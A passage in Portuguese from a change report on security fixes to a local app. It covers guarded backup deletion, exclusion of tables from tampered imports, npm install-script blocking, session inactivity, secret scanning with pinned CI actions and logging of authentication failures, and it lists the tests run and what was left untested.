- Testes: os dois de SEG-0-02 em `backup.security.test.ts` agora são normais e passam; `packages/domain/src/security-fixes.test.ts` (caminhos recusados e aceitos no Windows e no POSIX, reautenticação, exportação) e `apps/server/src/security-fixes.test.ts` (400/403/401/200 pela API); `features.test.tsx` (diálogos).

### SEG-0-03: importação adulterada e limpeza

- O que mudou: `services/exporter.ts` (`IMPORT_EXCLUDED_TABLES = sessions, backups, jobs`), usado por `setupFromExport`. `backup-folder.ts`: `backupRemovalRefusal` exige nome de carimbo (`^\d{8}-\d{6}(-\d{1,3})?$`), recusa ligação simbólica e junção (`lstat`) e exige caminho real filho direto do caminho real da raiz atual ou da padrão (`data/backups`, para os backups feitos antes de trocar a pasta; pequena extensão da decisão, porque essa raiz é do próprio servidor). `prune` só chama `rm` com essa liberação; senão registra `warn` com id e motivo, sem caminho.
- Testes: o de SEG-0-03 em `backup.security.test.ts` passa sem a marca; `security-fixes.test.ts` cobre nome errado, pasta fora da raiz, pasta funda, junção para a vítima e linhas hostis no banco (só o backup real é apagado, a vítima fica, o log não tem o caminho). O teste de ida e volta da importação passou a descontar `backups` e `jobs`.

### SEG-0-04: scripts de instalação

- O que mudou: `ignore-scripts=true` no `.npmrc`; o CI confere a linha antes do `npm ci`.
- Verificado: `npm ci` limpo no scratchpad com `package.json`, `package-lock.json`, `.npmrc` e os `package.json` dos workspaces: 369 pacotes em 22 s, código 0. Lá, `better-sqlite3` (alias de `better-sqlite3-multiple-ciphers`, que traz `prebuilds/`) criou e reabriu um banco cifrado (sem cabeçalho `SQLite format 3` nem o texto no arquivo; chave errada deu `SQLITE_NOTADB`); `@node-rs/argon2` gerou hash; `esbuild` 0.28.2 transformou TS e `vite` 8.3.8 carregou. Nenhum pacote precisou de script. Só no Windows.

### SEG-0-05: consulta de fundo e inatividade

- O que mudou: o cliente manda `X-Cupula-Background: 1` na consulta do sino e no `GET /status`; `Vault.authenticate(token, { activity })` valida e aplica o bloqueio sem renovar; `GET /status` nunca renova.
- Verificado: testes de domínio e de servidor com relógio controlado (consulta de fundo a cada 40 s por 16 min resulta em `423`; requisição comum no mesmo ritmo mantém a sessão aberta). No Chrome, a consulta do sino saiu com o cabeçalho.

### SEG-0-07: segredos e CI

- O que mudou: `scripts/scan-secrets.mjs` (sem dependências; lê o índice, mostra arquivo, linha e tipo sem o valor; roda `gitleaks protect --staged` se existir), `.githooks/pre-commit`, `git config core.hooksPath .githooks` aplicado neste repositório, scripts `prepare` e `scan-secrets` no `package.json`, instrução de `npm run prepare` no `SECURITY.md`. CI: ações fixadas por SHA (`actions/checkout@11d5960a326750d5838078e36cf38b85af677262` v4.4.0, `actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020` v4.4.0, `gitleaks/gitleaks-action@ff98106e4c7b2bc287b24eaf42907196329070c7` v2.3.9, obtidos com `git ls-remote`) e varredura em todos os arquivos.
- Verificado: `scripts/scan-secrets.test.ts` cria um repositório temporário, põe no stage segredos falsos montados em tempo de execução e confere os tipos detectados, o `.env` real, a ausência do valor na saída e que vale o índice, não a pasta. `node scripts/scan-secrets.mjs --all` no repositório: limpo.

### SEG-0-09: falhas de autenticação

- O que mudou: `vault.ts` registra `warn` `auth.failed` (ação, `requestId`, contagem), `auth.lockout` (quando a falha abre a espera) e `auth.throttled` (pedido recusado pelo limite). As rotas passam o `requestId`.
- Testes: domínio (login, unlock, troca, reautenticação, quinta falha e sexta recusada, sem senha nem token no log) e servidor (o `requestId` do log é o da resposta).

### SEG-0-06 e SEG-0-08

Sem mudança de código: registrados nos riscos aceitos do `SECURITY.md`.

### O que não foi testado

- Firefox, Edge e Safari (só Chrome). `npm ci` em Linux/macOS e o CI no GitHub (os SHAs foram conferidos, a execução não).
- O hook `pre-commit` precisa do bit de execução em Linux/macOS (`git update-index --chmod=+x .githooks/pre-commit` no commit); no Windows roda sem isso. `gitleaks` não está instalado aqui.
- Gravação real em UNC não foi tentada, de propósito: a regra é testada como função pura e pela API.
- Sessões antigas em `127.0.0.1` deixam de valer: depois da atualização é preciso entrar uma vez em `cupula.localhost`.
